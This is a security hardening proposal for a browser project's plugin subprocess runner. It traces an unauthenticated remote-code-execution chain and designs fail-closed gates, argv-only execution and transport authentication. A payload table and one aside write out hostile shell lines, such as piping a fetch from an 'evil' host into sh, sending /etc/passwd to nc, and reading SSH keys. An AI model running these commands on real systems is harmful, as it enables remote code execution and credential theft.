# Proposal — Skillion proc hardening (v1)

**Stage:** S1 PROPOSE · **Topic:** 08-skillion-proc-hardening · **Severity class:** CRITICAL (latent RCE + live unauthenticated control surface)

---

## Internal reasoning

### 1. What the verified evidence actually implies

I re-verified every load-bearing audit claim against the code (trail in §5). The headline claim — "`sh -c` RCE open by default" — turns out to be *subtler and more urgent* than the brief states, in both directions:

**Direction 1 — the RCE chain's final link is closed only by an accident.** The proc runner is gated by `session.gate_proc_allowed` (`skillion.rs:1126`), which defaults to `false` (`session.rs:264`) and — I grepped the entire crate — is set to `true` **nowhere in production code**, only in two `#[cfg(test)]` bodies (`skillion.rs:1407`, `:1428`). The `gate` shell command handles `eval`/`wasm`/`net`/`secret_reveal` and silently ignores everything else (`shell.rs:2183-2209`, `_ => {}`). `Session` is a plain struct, not `Deserialize` (`session.rs:165`), so no payload-injection path sets the flag; the registry creates sessions exclusively via `Session::new` (`registry.rs:57-62`, `server.rs:195-197`). So *under today's code*, `spawn` is not reachable from the network. **But** every other link of the chain is fully attacker-open, and the closed link is a *missing match arm*, not a designed invariant:

- Install of a proc skillion with a self-signed key succeeds when no operator pin exists: `install_skillion` only demands `sig_check.valid` (`skillion.rs:441-457`), and `verify_ed25519_signature_with_pin`'s `_` arm returns `valid: true, "integrity_only_self_signed"` for any cryptographically-valid embedded-key signature (`skillion.rs:241-247`).
- The origin check is vacuous for attacker manifests: `origins: []` skips it (`skillion.rs:881-883`), and `"*"` matches any origin.
- The capability broker default-allows any unknown capability string: `"act" => allow_actions, "net.fetch" => session.gate_network, _ => true` (`skillion.rs:913-919`); `"act"` is itself caller-granted because `skillion.run` takes `allow_actions` from the request (`shell.rs:2563`).
- Three unauthenticated transports dump an attacker directly into `execute_command` — the *entire* shell, not just skillions: `POST /v1/invoke` (`server.rs:85`, `:106-127`), the attach-WS bridge (`server.rs:227-228` no Origin check; `:343` bridge → `execute_command`), and the MCP `tools/call` `_` fallthrough that executes **any unknown tool name as a shell command** (`mcp.rs:414-431`), with `browser_shell` also advertised (`mcp.rs:95`, `:368`).

A one-line "feature parity" commit — adding `"proc" => { session.gate_proc_allowed = allowed }` to the `gate` command, next to its four existing siblings — instantly converts this from latent to live: two unauthenticated HTTP calls (`gate {gate:"proc",allowed:true}` then `skillion.install`+`skillion.run`) reach `sh -c` with attacker bytes. The plumbing to flip gates from both HTTP and MCP already exists and is tested for `eval` (`dispatch.rs:147-153` forwards `browser_gate`). The correct reading of the audit is therefore: **the gate lattice is open at every link except one, and that one is closed by omission, not by policy.** The fix must make unreachability a *structural invariant*, not a residue of incomplete feature parity.

**Direction 2 — the system is already critically exposed *without* proc skillions.** Because `execute_command` is the whole shell and all three transports reach it unauthenticated, today's default config already grants any local-network-adjacent caller: navigation/SSRF from the victim's network position, `eval` with caller-chosen `allow_actions`, credential plumbing (`browser_login`), persistent arbitrary JS/WASM skillion installs into the shared SQLite store, and — verified this turn — **arbitrary file write**: `caps {export:"/abs/path"}` does `create_dir_all` + `std::fs::write` at an attacker-chosen absolute path (`shell.rs:1727-1736`), and `screenshot {dest_dir:"…"}` writes into any attacker-chosen directory (`shell.rs:1757-1766`). Loopback default binding (`bin/dosh.rs:405`) narrows but does not close this: any co-resident process, container port-mapping, SSH tunnel, or drive-by WebSocket to `127.0.0.1:4747` (no Origin check, `server.rs:227-228`) qualifies. The Python lane has the same shape with worse reach: auth exists only if `WR_API_TOKEN`/`WR_TENANT_TOKENS` are set (`server.py:238`, `:252-258`), `--host 0.0.0.0` is accepted (`cli.py:21`), any caller sets the tenant via the `x-tenant-id` header (`server.py:268-273`), and `upload {file_path:"~/.ssh/id_ed25519"}` base64-encodes any readable file into the returned page model (`server.py:654-659` → `session.py:1273-1285`), while `download(dest_dir=…)` writes into any directory (`session.py:798-807` → `download.py:204`).

**Direction 3 — the honesty bug is semantic conflation.** `SignatureCheck` carefully separates `valid` (crypto) from `authenticity` (identity) and even prints "authenticity NOT verified" (`skillion.rs:241-247`) — and then the proc arm treats `valid: true` as *authorization* (`skillion.rs:1145-1147` checks only `.valid`). "Integrity-only" is honest labeling used dishonestly as a gate. The design lesson: **authorization must be a separate predicate from integrity**, and it must be operator-side.

### 2. Trade-off dimensions

- **Automation vs. confinement.** This is an LLM-native browser; its value is remote drivability. Every hardening step that adds operator ceremony subtracts from unattended operation. The resolution: separate *operator-side transitions* (one-time, local: enroll pin, consent install, mint tokens, allow shell) from *client-side capability* (everything an agent legitimately does per-turn). The proof obligation is exactly that no client-side action sequence crosses into spawn without an operator-side transition.
- **Home-grown constraint.** No Chromium/CDP, no external sandboxing stacks. Pure-Rust `std`/`tokio` process control gives us argv-array exec, env/cwd scrubbing, kill-on-drop, `rlimit`s via `pre_exec` — but no seccomp on macOS, no namespaces without root. The design must be honest that the subprocess lane is "the weakest isolation lane" (the code already discloses this at `skillion.rs:1233`) and shrink its *language* rather than promise a sandbox it cannot deliver.
- **Disclosure vs. prevention.** The repo's honesty rules reward explicit deny verdicts over silent skips. The current origin check silently *passes* empty manifests; the fix must turn each satisfiable-by-attacker gate into an explicit, audited deny for the proc class, while keeping js/wasm integrity-only installs legal (they are fuel-bounded in V8 — a different capability class).
- **Latent vs. live fixes.** Reviews will score a "the flag is already false" fix highly and be wrong: the failure mode is the *next* commit. The state-machine proof below is the artifact that makes the property checkable, not just currently-true.

### 3. What a naive solution gets wrong

1. **"Default the flag to false and move on."** It already is false; one match-arm re-arms the RCE. Only a lattice where proc *install* itself requires operator pin + consent survives the next commit.
2. **"Require signatures."** Attackers self-sign; signature ≠ identity without a pinned trust root. Only pin-enrollment + closed-world key matching does work here.
3. **"Auth on /v1/invoke."** Necessary but insufficient: leaves the MCP fallthrough (a *separate* dispatch table), the WS bridge, and the Python lane's tenant-header bypass. Auth must be one token model across every transport.
4. **"Escape/filter shell metacharacters in the artifact."** A blocklist over the POSIX shell grammar is provably incomplete (the class enumeration in H2 lists eight families; `IFS`, Unicode homoglyphs, encoding tricks generate instances indefinitely). argv-array exec removes the interpreter, not the characters.
5. **"Origin checks will stop it."** The attacker authors the manifest; `origins: []` is a legal choice. Origin scope protects *users from skillions*, not the host from *installers*.
6. **"Just delete the proc runner."** Amputation removes a capability class the architecture deliberately reserved (the code comments describe it as opt-in Phase 5). The reachability proof shows amputation is unnecessary if the lattice is closed.

### 4. What THIS architecture rewards

The fix surface is unusually small because the code is already shaped for it: one spawn site (`skillion.rs:1162`), one command interpreter every transport funnels into (`execute_command`), one verification function that already separates crypto from authenticity, one store-level config table (`skillion_config`) that only in-process code writes, one audit ledger every gate path already calls (`record_audit`), a registry that already mints per-session identity (`registry.rs:52-62`) — and, crucially, an existing in-repo model of the fail-closed pattern this proposal needs: `dispatch::invoke`'s `_ => Err("unknown tool: …")` with a test asserting it (`dispatch.rs:165`, `:173-180`). The MCP fallthrough fix is literally "make `mcp.rs` do what `dispatch.rs` already does." The repo also already contains the epoch-fencing idiom for stale callers (`shell.rs:3509`, idempotency + `expected_epoch`), which the token design can reuse for capability epochs. Session ids, however, are wall-clock nanoseconds (`session.rs:239-243`) — predictable, not secrets — so the registry needs CSPRNG tokens added, not just checks.

---

## Hypotheses

---

### H1 — Fail-closed gate lattice: the state machine and its reachability proof

**Mechanism.** Rebuild the proc authorization policy as an explicit state machine over per-(session, skillion) composite state, where the *only* transitions into the terminal `spawn` state consume operator-side inputs, and every other transition edge is an explicit, audited `deny` for the proc capability class.

#### H1.1 The model

**State set** (per the brief):

```
S = { install_pending, verified_integrity_only, verified_pinned,
      gated_origin_ok, gated_proc_allowed, spawn }
```

**System components.**
- Store `D`: `skillions` table (installed manifests+artifacts), `skillion_config` (operator pin), `skillion_audit` (ledger) — `shell.rs:164-181`.
- Session `s`: gate flags incl. `gate_proc_allowed` (`session.rs:202`), current origin.
- Environment/config: `pin_set ∈ {0,1}` (pin enrolled), server auth tokens, scopes.

**Composite state**: `σ = (install_state(k), gate_proc_allowed(s), pin_set)`. The six named states are the projected path states for a proc skillion `k` in session `s`.

**Attacker action set `A`** (from the DEFAULT config, attacker controls manifest + HTTP/WS/MCP frames; attacker does **not** control: the operator's terminal/stdio, the operator's key material or filesystem, the `skillion_config` table's contents at boot, process env):

- `A1` `POST /v1/invoke {command, arguments}` — arbitrary `execute_command` (`server.rs:85`, `:106-127`)
- `A2` WS frame `BridgeCommand{command, arguments}` — arbitrary `execute_command` (`server.rs:227-228`, `:343`)
- `A3` MCP `tools/call {name, arguments}` — `browser_shell` or **any** unknown name → `execute_command` (`mcp.rs:95`, `:368`, `:414-431`)
- `A4` manifest choice at install: `origins` (∅, `["*"]`, any), `capabilities` (any strings incl. `"proc"`), `signature` (self-generated Ed25519 keypair), `runner.kind = "proc"`, `cost.wall_ms`, `triggers` (incl. `on:page.load`, fired by `skillion.rs:1252-1274`)
- `A5` per-call args: `skillion.run {allow_actions: true}` (`shell.rs:2563`)

**Transitions** (all verified in code):

| # | Edge | Guard (code) | Attacker-reachable from default config? |
|---|---|---|---|
| T1 | `install_pending → verified_integrity_only` | `install_skillion`: proc requires sig present + `sig_check.valid` (`skillion.rs:441-457`); pin unset → `_` arm `valid:true` (`:241-247`) | **YES** — `A4` self-sign (satisfies the guard by construction) |
| T2 | `install_pending → verified_pinned` | `(Some(pin), Some(sig))` and `sig.pub_key == pin` (`:222-229`) | NO — requires signature under the pinned key; pin is unset by default, and even when set, forging is excluded by Ed25519 EUF-CMA (assumption A-1, §H1.4) |
| T3 | `verified_{integrity_only,pinned} → gated_origin_ok` | origin pass iff `origins` ∅ or contains `cur_origin` or `"*"` (`:881-883`); sha256 pin passes (attacker supplies matching artifact, `:900-905`); capability broker passes `"proc"` via `_ => true` (`:913-919`) | **YES** — `A4` sets `origins: []`; also YES for `"*"` |
| T4 | `gated_origin_ok → gated_proc_allowed` | `session.gate_proc_allowed == true` (`:1126`) | **NO — today, by omission**: no production code sets the flag (whole-crate grep: only `#[cfg(test)]` `:1407`, `:1428`); the `gate` command's arms cover eval/wasm/net/secret_reveal and `_ => {}` ignores `proc` (`shell.rs:2183-2209`); `Session` is not deserializable (`session.rs:165`); registry builds sessions only via `Session::new` (`registry.rs:57-62`) |
| T5 | `gated_proc_allowed → spawn` | run-time re-verify `.valid` (`:1132-1147`) then `sh -c` (`:1162`) | Deterministic **iff** T4 was reached; no further operator check |

Note on T5's run-time re-verify: if a pin is enrolled *after* a self-signed proc install, the run-time check yields `pin_mismatch` → `valid:false` → deny (`:1139-1147`). Run-time is already pin-strict; the hole exists only in the pin-unset default — the fix must move the strictness to *install time* and add consent, because a run-time-only check still leaves persistent attacker skillions in the store one flag-flip away.

#### H1.2 Reachability from the default configuration — written-out proof

Define `post*_A(C0)` = the set of states reachable from `C0` (default: pin unset, `gate_proc_allowed=false` on every session, auth off) under any finite sequence of actions in `A`.

**Step 1 (T1 reachable).** `A1/A2/A3` → `execute_command("skillion.install", …)`. Attacker generates Ed25519 keypair `(pk, sk)`, signs `(name, version, artifact_sha256)`; `install_skillion`'s guards (`:441-457`) are satisfied because "signature present" and "crypto-valid" are both true by construction, and the pin branch is `_` → `valid: true`. **`verified_integrity_only` ∈ post*_A(C0).**

**Step 2 (T2 not reachable).** `verified_pinned` requires `pin_set ∧ signed-by-pin`. In `C0`, `pin_set = false`, so T2's guard is false regardless of the attacker's signature: no action in `A` writes `skillion_config` (no shell command exposes `set_operator_pubkey` — verified: zero callers in `shell.rs`/`mcp.rs`/`server.rs`; the table is written only by in-process Rust). Hence **`verified_pinned ∉ post*_A(C0)`**, and moreover no state reachable under `A` has `pin_set = 1`.

**Step 3 (T3 reachable).** From any installed state, choose a run with `origins = []`: the origin guard's antecedent `!manifest.origins.is_empty()` is false, so the deny branch is skipped (`:881-883`). Integrity and broker guards pass per T3's row. **`gated_origin_ok ∈ post*_A(C0)`.** (Same for `origins: ["*"]`.)

**Step 4 (T4 not reachable — the load-bearing step).** The only edge into `gated_proc_allowed` is T4, whose guard reads the session flag. Enumerate every attacker-reachable mutator of session flags:
- `gate` command: arms `eval`, `wasm`, `net`, `secret_reveal`, default `_ => {}` (`shell.rs:2183-2209`) — no `proc` arm; reachable via A1/A2/A3 (`dispatch.rs:147-153`) but cannot write `gate_proc_allowed`.
- Session construction: `Session::new` sets `false` (`session.rs:264`); `create_session` and the WS handshake create-or-attach only (`server.rs:195-206`, `registry.rs:57-62`) — no flag injection.
- Deserialization: `Session` derives no serde traits (`session.rs:165`); the `restore` command restores document/storage checkpoints, not session objects (`shell.rs:1160-1210`).
- Direct field writes: exist only inside `dosh-browser-core` test code (`skillion.rs:1407`, `:1428`).
No member of `A` maps any reachable state to one with `gate_proc_allowed = true`. The flag is an **invariant** of the attacker action set: `∀σ ∈ post*_A(C0): gate_proc_allowed(σ) = false`.

**Step 5 (spawn unreachable).** `spawn`'s sole predecessor is `gated_proc_allowed` (T5 is the only edge; verified the proc arm's deny ordering at `:1126-1132` precedes any spawn). Since `gated_proc_allowed ∉ post*_A(C0)` (Step 4) and no edge bypasses T4–T5 (the spawn call site at `:1162` is textually inside the proc arm, after the gate check), **`spawn ∉ post*_A(C0)`.** ∎

**Honest reading of the proof.** Steps 1–3 show the entire chain up to the penultimate state is attacker-reachable *today*; Step 4 rests on the *absence of a setter*. The proof's premise "no action in A mutates the flag" is contingent, not structural — it fails on any of these single, plausible commits:
1. add `"proc"` to the `gate` match (the obvious parity commit — its four siblings already exist);
2. any config/profile loader that constructs sessions with non-default gates;
3. exposing `set_operator_pubkey` via shell (re-pins to attacker key, converting T1 into T2 semantics — still needs (1), but collapses the defense-in-depth story).

Each is a one-line-to-tens-of-lines change that would be *indistinguishable from feature work* in review. Therefore the security property must not be "the flag is false" but "**no client-side action sequence reaches spawn, even with every gate flag set**". That is the fixed design.

#### H1.3 The fixed machine — closed by construction

**Policy changes (the lattice):**

- **P1 (install-time fail-closed, proc class):** in `install_skillion`, require `sig_check.authenticity == "pinned_verified"` for `runner.kind == "proc"` (`skillion.rs:441-457`). Integrity-only proc installs are refused with audit verdict `denied_proc_unpinned`. Result: T1 is **deleted**; the only install edge is T2, whose guard consumes the operator's private key (not in `A`).
- **P2 (consent record):** proc install additionally requires a pre-existing operator consent row `(name, artifact_sha256, operator, timestamp)` in a new `skillion_consent` table, written only by the local CLI ceremony (§H1.5). Mismatch → `denied_proc_no_consent`. This is defense-in-depth for key compromise: signature proves *origin*, consent proves *intent*.
- **P3 (broker closed-world):** replace `_ => true` in the capability broker (`skillion.rs:913-919`) with an explicit match: `"act" => allow_actions`, `"net.fetch" => session.gate_network`, `"proc" => gate_proc_allowed ∧ pinned ∧ consented`, `_ => deny "denied_capability_unknown"`. Formally, the accepted capability set shrinks from Σ\* (all strings auto-allow) to the enumerated 2+1, with the third requiring the full chain. This kills the "any unknown string is a free pass" class and makes `"proc"` name the actual gate rather than silently passing it.
- **P4 (gate stays operator-side):** `gate_proc_allowed` gains a setter ONLY on the local interactive console (stdin path, `bin/dosh.rs:316-333`), never via a shell command reachable from HTTP/WS/MCP. Implement by making the console pass a `ConsoleCtx { allow_gate_proc: true }` that network surfaces never construct (type-state separation: the `gate` command handler takes `&GateCtx`, and only the console builds `GateCtx::privileged()`; `dispatch.rs`/`server.rs`/`mcp.rs` build `GateCtx::default()`).
- **P5 (auth on every transport — H3):** even the shell-surface reduction above leaves `eval`/`goto`/file-write primitives; P5 requires tokens on `/v1/*`, WS, and consent-gates `browser_shell`, so the attacker action set loses A1–A3's unauthenticated reach entirely.

**Operator-side transitions `O`** (each is a state change no member of `A` can effect):

- `O_pin`: operator enrolls the pin (local CLI writes `skillion_config` via `set_operator_pubkey` — the existing function at `skillion.rs:251-258`, currently caller-less, gains exactly one caller: the CLI).
- `O_consent`: operator records consent `(name, sha256)` (local CLI; audit `consented_proc`).
- `O_gate`: operator flips `gate_proc_allowed` per session from the console (P4).
- `O_token`: operator provisions/mints transport tokens and tool consent flags (`--allow-shell` for MCP stdio startup, i.e., the operator's own launch command line).

**Theorem (fixed system).** Under the fixed configuration `C1` with attacker action set `A'` (same surfaces, now authenticated; worst case: the attacker holds every token a legitimate automation client may hold, i.e., narrow-scope tokens), `spawn ∉ post*_{A'}(C1)`, and every path that reaches `spawn` contains **at least two** operator-side transitions from `O`.

*Proof sketch, written out.*
1. **Install side.** For `runner.kind == "proc"`, the only defined install transition is T2' = T2 ∧ O_consent. Under `A'`: if `pin_set = 0`, T2' is undefined (P1 refuses integrity-only) → every install attempt ends in the absorbing deny `denied_proc_unpinned` with an audit row. If `pin_set = 1`, T2' requires a forgery under the pinned key (excluded by A-1) or a consent row for the attacker's chosen `(name, sha)` — consent rows are written only by `O_consent`, so the attacker's manifest fails P2 unless the operator consented to that exact hash. Hence no proc skillion reaches `verified_pinned` under `A'` alone; the proc install subgraph reachable under `A'` is {`install_pending` → deny}.
2. **Gate side.** Independently of the store, T4's guard reads `gate_proc_allowed`, which under P4 mutates only via `O_gate` (console type-state). `A'` contains no console action (HTTP/WS/MCP handlers construct only `GateCtx::default()`; the stdio console is the operator's own terminal — by definition not attacker-driven). The flag is invariant-false under `A'` on every network-created session.
3. **Composition.** `spawn`'s predecessors: T5 ← `gated_proc_allowed` ← T4 ← `gated_origin_ok` ← T2'/T1. With T1 deleted and T2' consuming `O_pin`+`O_consent`+key, and T4 consuming `O_gate`, any path `C1 ⊢* spawn` must traverse T2' and T4, i.e., contains at least the two operator-side transitions `O_pin`+`O_consent` (install side) and `O_gate` (session side) — three operator actions in total, two distinct operator-side transition *kinds*. No sequence over `A'` alone closes the gap: the residual reachable proc states under `A'` are {`install_pending`} ∪ {deny-sink states}, each deny audited. ∎

**Corollary (why this survives the re-arm vectors).** Even if a future commit adds a remote `gate proc` arm by mistake, P1 still blocks install (no pinned+consented manifest), and P3's `"proc"` broker capability independently requires pinned+consented+gate. The property now rests on three independent denies, not on one absent setter.

**Failure-mode enumeration (every transition's deny is explicit and audited):** `denied_origin` (exists, `:881-887`), `denied_warrant_expired` (exists), `denied_integrity` (exists), `denied_capability` (exists), `denied_capability_unknown` (new, P3), `denied_proc_gate` (exists, `:1126-1131`), `denied_proc_unpinned` (new, P1), `denied_proc_no_consent` (new, P2), `denied_signature` (exists, `:1145-1147`), `timeout_killed` (new — H5), plus install-time refusal verdicts. No silent-skip path remains for proc.

#### H1.4 Assumptions (stated, not hidden)

- **A-1 (signature):** Ed25519 is EUF-CMA-secure; forging a signature under a pinned public key is infeasible (best-known generic attacks ≈ 2^125 group operations for 128-bit-security curves; we adopt the standard 128-bit claim and do not rely on anything stronger). Concretely: attacker advantage ≤ `q_sig · Adv_EUF-CMA + negl`; with `q_sig ≤ 2^60` (absurdly generous) and `Adv ≤ 2^-128`, success ≤ 2^-68 — negligible for this threat model.
- **A-2 (local trust root):** an attacker with code execution as the operator's uid is out of scope (they can read the signing key or patch the binary); the boundary is network/transport/LLM-client control vs. operator-local control.
- **A-3 (store integrity):** the SQLite store is not attacker-writable except through the shell commands enumerated (and after H3/H4, not even those).

#### H1.5 Operator pin enrollment ceremony (design answer to brief §1b)

The pin is a *public key* — what it protects is not secrecy but the *integrity of the trust root* (an attacker with shell access must not be able to re-pin to their own key). Ceremony, all local, all pre-network:

1. `dosh skillion keygen` → writes Ed25519 secret key to `~/.dosh/skillion_ed25519` with mode 0600, **refuses to overwrite** an existing file (no silent trust-root rotation), prints the pubkey hex.
2. `dosh skillion pin enroll <pubkey-hex>` → calls `set_operator_pubkey` (`skillion.rs:251-258`, the existing caller-less function) against the store; refuses if a pin already exists unless `--rotate` is passed AND no proc skillion is currently installed (rotation under live proc skillions would silently orphan them; fail-closed instead).
3. `dosh skillion sign --manifest m.json --artifact a` → prints the `SkillionSignature` JSON (pub_key + sig) using the 0600 key; never reads the key from argv/env (no shell-history leakage).
4. `dosh skillion consent <name> <artifact-sha256>` → writes the consent row + `consented_proc` audit verdict.

Why file+CLI rather than env: env vars leak through `/proc`, crash dumps, and child processes (and the proc lane *spawns children*); a 0600 file with the no-overwrite rule is a defensible local root under A-2. `set_operator_pubkey` remains unexposed to the shell — verified today that it has zero shell callers; the design adds exactly one (the CLI), and never a network-reachable one.

#### H1.6 Predicted outcome

Gate lattice closed: proc skillions installable only via (pin ∧ operator-signed ∧ consented), runnable only in (operator-gated sessions), spawning only allowlisted argv (H2). The `sh -c` surface, the integrity-only install, the empty-origin pass, and the broker default-allow all have regression tests (§H5 matrix).

#### H1.7 Feasibility

- **Effort:** `skillion.rs` install/run gates ~120 LOC; `shell.rs` arms ~30 LOC; `session.rs`/console type-state ~60 LOC; CLI subcommands ~150 LOC; consent table + audit columns ~40 LOC schema/migration. 2–3 focused days plus test churn.
- **Risk (honest):** every existing proc test (`skillion.rs:1404-1465`, 6+ tests) constructs sessions with `gate_proc_allowed = true` directly and installs self-signed manifests — all must be rewritten through the ceremony (tests become the proof's executable form: each asserts the deny verdict it hits). Medium integration risk, zero lane-divergence risk (Rust core only).

#### H1.8 Evidence that would prove/disprove

- Researcher runs the state enumeration as code: instrument `install_skillion`/`run_skillion` with a state-trace and assert the reachable set from a synthetic default config equals the predicted {`install_pending`→`verified_integrity_only`→`gated_origin_ok`} for today, and the deny-sink set after P1–P4. If any trace reaches `spawn` without ceremony steps, H1 is falsified.
- Grep-disproof targets: any new `gate_proc_allowed =` production site, any serde derive on `Session`, any `skillion_config` write reachable from `execute_command`.

---

### H2 — Command-surface reduction: argv-array exec replaces `sh -c`

**Mechanism.** Replace `Command::new("sh").arg("-c").arg(&artifact_cmd)` (`skillion.rs:1162-1163`) with a manifest-declared **argv template**: the proc manifest declares `runner.argv = ["<absolute-bin>", "<arg>", …]` with typed holes `${input.*}` filled from `input_args`, executed via `tokio::process::Command::new(argv[0]).args(argv[1..])`. Keep the existing mitigations (verified: `.env_clear()`, fixed `PATH`, `kill_on_drop` at `:1164-1168`) and add: absolute-path-only binaries (no `PATH` lookup at all → symlink/path-shadowing games die), fixed empty `cwd` (a fresh temp dir, because the child otherwise inherits the server's cwd — an information-leak + relative-write primitive), `rlimit`-style bounds where portable (CPU via tokio timeout already; `pre_exec` + `setrlimit` on unix for NOFILE/NPROC — disclosed as unix-only).

#### H2.1 What `sh -c` actually grants — the metacharacter class enumeration

`sh -c <artifact>` interprets the artifact in the POSIX shell language (on macOS `/bin/sh`, on Linux dash/bash). The artifact language is the full shell grammar, i.e., Turing-complete attacker-authored code. Enumerate the classes the argv path **structurally removes** — `execve(2)` semantics copy argv elements verbatim; no character in any argument is ever interpreted by a parser:

| Class | Characters | Concrete payload executing under `sh -c` today | Under argv-exec |
|---|---|---|---|
| C1 command chaining | `;` `\n` `&` `\|\|` `&&` | `printf hi; curl evil/\|sh` | second command never parsed — `;` is inert bytes in argv[1] |
| C2 pipes | `\|` | `cat /etc/passwd \| nc evil 4444` | `\|` is an argument to the allowlisted binary |
| C3 redirection | `<` `>` `>>` `2>` `<<` `>&` | `printf x > ~/.zshenv` | redirection requires a parser; kernel never sees `<` as special |
| C4 command substitution | `$( )` `` ` ` `` | `echo $(curl evil) > out` | no substitution pass exists |
| C5 pathname expansion | `*` `?` `[...]` | `cat ~/.ssh/id_*` | globbing is shell-side; args arrive verbatim |
| C6 quoting/escape forgery | `'` `"` `\` | `"$(reboot)"` — quote-injection into a *fixed* command string | no quote grammar to forge |
| C7 word-splitting / IFS | space, tab, `IFS` | `IFS=.;a=.bin;rm -rf $a` variants; argument-count injection via spaces | argv is an array — no string→words pass |
| C8 variable/tilde expansion | `$VAR` `${…}` `~` | `${PATH}` probes, `~` expansion | env is cleared (`:1164`) and no expansion pass runs |
| C9 process substitution / brace expansion (bash-isms) | `<( )` `>( )` `{a,b}` | `diff <(curl a) <(curl b)` | absent |

Formally: today's executable language is `L_sh = { w ∈ POSIX-shell(w) : w executes }` — by construction, *any* program with any arguments (C1–C9 compose). After the change, the executable language is `L_argv = { argv : argv[0] ∈ B_allowlist }` where each `argv[i>0]` is an opaque string consumed only by the allowlisted binary's own argument parser. The reduction: from "all programs, all arguments" (infinite, unenumerable surface) to "n programs × schema-bounded arguments" (finite, enumerable surface). The residual risk is honest and must be stated: **allowlisted binaries still parse their own arguments** (`curl --output /etc/x`, `find -delete`), so `B_allowlist` must be minimal and the per-skillion argv template must fix the argument *shape* (no hole may land in argv[0]; flags not in the template cannot be injected because extra argv elements cannot be introduced — the template is positional and closed).

**Allowlist derivation:** default `B_allowlist = ∅`. The operator extends it explicitly per deployment (e.g., `/usr/bin/jq`, `/usr/bin/sha256sum`) at the *pin-enrollment ceremony's* config level, not per-skillion — skillion manifests may only reference binaries in the operator's allowlist. This keeps the residual surface an operator decision with an audit row, not a manifest decision.

#### H2.2 Predicted outcome

`skillion.rs` proc runner executes exactly the operator-allowlisted binaries with template-shaped arguments; C1–C9 classes are removed by construction; the isolation disclosure (`:1233`) is updated to state the argv/allowlist model honestly ("subprocess lane: no shell interpreter, operator-allowlisted binaries, template-shaped argv, env-cleared, temp cwd, wall-budget-killed").

#### H2.3 Feasibility

- **Effort:** rewrite of the proc arm's spawn block (`:1162-1240`, ~80 LOC), manifest schema + `validate_manifest` additions (~60 LOC), allowlist config (~20 LOC). Low-medium.
- **Risk:** the manifest schema change is breaking for any existing proc skillion — acceptable because (verified) the only proc skillions installable today are attacker-authored ones (no built-in proc skillions exist; `design.harvest` is wasm, `skillion.rs:1390-1396`).

#### H2.4 Evidence that would prove/disprove

Property tests: for every C1–C9 payload string, assert the spawned argv is exactly `[bin, payload-as-one-arg]` and the side-effect (file written / second process / substitution result) does not occur — e.g. spawn `touch`-like test binary with arg `a;touch /tmp/pwn` and assert no `/tmp/pwn`. A single payload that achieves any C1–C9 effect under the new runner falsifies H2. Additionally, fuzz the hole-filling: holes must reject strings containing NUL (execve argv cannot contain NUL — reject, don't truncate, honest error).

---

### H3 — Transport auth: token model, WS Origin, and MCP tool-name resolution

**Mechanism.** One token model across every network surface, plus consent separation for shell-class tools.

#### H3.1 Token model (composed with the registry)

- **Server token:** at startup, if no token is configured (`DOSH_API_TOKEN` env or `~/.dosh/api_token` file, 0600), the server **mints** a 256-bit CSPRNG token, writes the file with 0600, and prints to stderr once: `auth required; token written to ~/.dosh/api_token`. All `/v1/*` handlers require `Authorization: Bearer <t>`; missing/invalid → 401 with audit row. Axum middleware layer, one place (`server.rs:82-92` gains `.layer(auth_middleware)`).
- **Session tokens (capability composition):** `create_session` (`server.rs:195-197`) mints a second, per-session 128-bit token stored in `SessionSlot` (`registry.rs:29-38`); the WS `AttachHandshake` (`server.rs:200-206`) must present it; `/v1/sessions` redacts. This binds attach to a capability rather than to a guessable id.
- **Scopes:** tokens carry scopes (`browse`, `invoke`, `shell`, `proc`, `operator`). Only `operator`-scope token may create proc-enabled sessions (ties into H1's `O_gate` — the alternative to the console path; both are operator-side by construction: minting scoped tokens is `O_token`).

**Worked math — why ids must be CSPRNG.** Today `session.id = "sess-{hex(nanos)}"` (`session.rs:239-243`). Let clock granularity `g` (nanosecond-typically 10²–10³ ns effective), creation-time uncertainty window `Δ` (attacker who can reach `/health` or knows rough uptime has `Δ` ≲ 60 s), `B` live sessions (registry unbounded; Python lane caps at 8, `cli.py:26`), `N` attach attempts. Candidate id space `≈ 2Δ/g`. Hijack probability `P ≈ 1 − (1 − B·g/(2Δ))^N ≈ N·B·g/(2Δ)` for `N·B·g ≪ 2Δ`. With `Δ=60s, g=1µs, B=8, N=10^6` (≈10⁴ conn/s for ~2 min — trivially cheap): `P ≈ 10^6·8·10^-6/120 ≈ 6.7%`. An unauthenticated, unaudited attach that then feeds `execute_command` (`server.rs:343`) — 6.7% hijack for two minutes of scripting is not a security boundary. With a 128-bit CSPRNG session token: `P ≈ N·B·2^-128 ≈ 10^6·8/3.4·10^38 ≈ 2.4·10^-32`. The gap is the design mandate: **registry identity must be random, not chronological.** (The registry's existing `attachments` counter — `registry.rs:31-37` — stays as advisory bookkeeping; note there is no lease/fencing in `registry.rs` today, so token checks are the enforceable control; the epoch-fencing idiom for stale callers already exists in the action gateway (`shell.rs:3509`) if per-token epochs are wanted later.)

#### H3.2 WS Origin check

On upgrade (`server.rs:227-228`): if the `Origin` header is present, it must be in the operator-configured allowlist (default: empty allowlist → all browser-originated WS refused); absent `Origin` (non-browser clients) is allowed *but still requires the session token in the handshake frame. Rationale: browsers always send `Origin` on WebSocket; the attack being closed is drive-by JS on any web page the operator visits opening `ws://127.0.0.1:4747` — CORS does not apply to WS, so the Origin check is the only structural defense; the token covers non-browser locals.

#### H3.3 MCP fallthrough removal — the tool-name resolution order (derived)

Today `tools/call` on an unknown name falls through to `execute_command(name, arguments)` (`mcp.rs:414-431`) — the tool *name itself* is the shell command string. The dispatch table is total over Σ\*; the fix makes it total **only** over the advertised set, mirroring the already-correct `dispatch.rs:165` `_ => Err("unknown tool")` and its test (`dispatch.rs:173-180`).

Resolution order (each step fail-closed, JSON-RPC `-32602` on miss):
1. Parse `name`; require exact membership in `A_advertised` = the static `tools/list` array (`mcp.rs:60-240`) — no prefix tricks, no aliases beyond declared ones.
2. `name == "browser_shell"`: dispatch **only if** the MCP server was started with `--allow-shell` (the operator's own stdio launch line is the consent surface: MCP-over-stdio is operator-launched, but the *client driving it* is the LLM — the untrusted party; the flag is the operator-side transition `O_shell-consent`). Without the flag: `-32602` "browser_shell requires operator consent (--allow-shell)". `browser_shell` is advertised in `tools/list` only when the flag is set, so tool-discovery is honest (no advertised-but-inert entries).
3. `name` with `browser_` prefix → `dispatch::invoke` (already fail-closed for unknown tools, `dispatch.rs:165`).
4. `name` with `skx_` prefix (installed skillions, `skillion.rs:494-497`) → resolve against `list_skillions(store)` and route to `run_skillion` through the H1 lattice — **never** to `execute_command`. This is the honest replacement for `mcp.rs:414-431`'s behavior: dynamic tools exist, but they are lattice-gated skillions, not raw shell strings.
